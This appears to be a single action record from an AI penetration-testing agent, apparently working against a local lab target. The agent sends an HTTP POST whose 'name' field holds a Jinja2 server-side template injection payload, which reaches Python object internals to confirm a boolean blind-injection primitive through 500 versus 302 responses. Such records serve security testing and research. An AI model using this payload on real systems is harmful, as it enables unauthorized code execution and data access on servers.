# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证true分支是否稳定触发500以确认盲注原语

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回500则500/302布尔盲注原语成立","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ\", \"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"name={% if 1==1 %}{{''.__class__.__mro__[1].__subclasses__()[0].__init__.__globals__}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32789/profile\"}","human_readable_thought":"验证true分支是否稳定触发500以确认盲注原语","identifier":"verify_true_branch_500","next_movements":[{"id":"fix_false_branch_302","op":"done"}]}
```

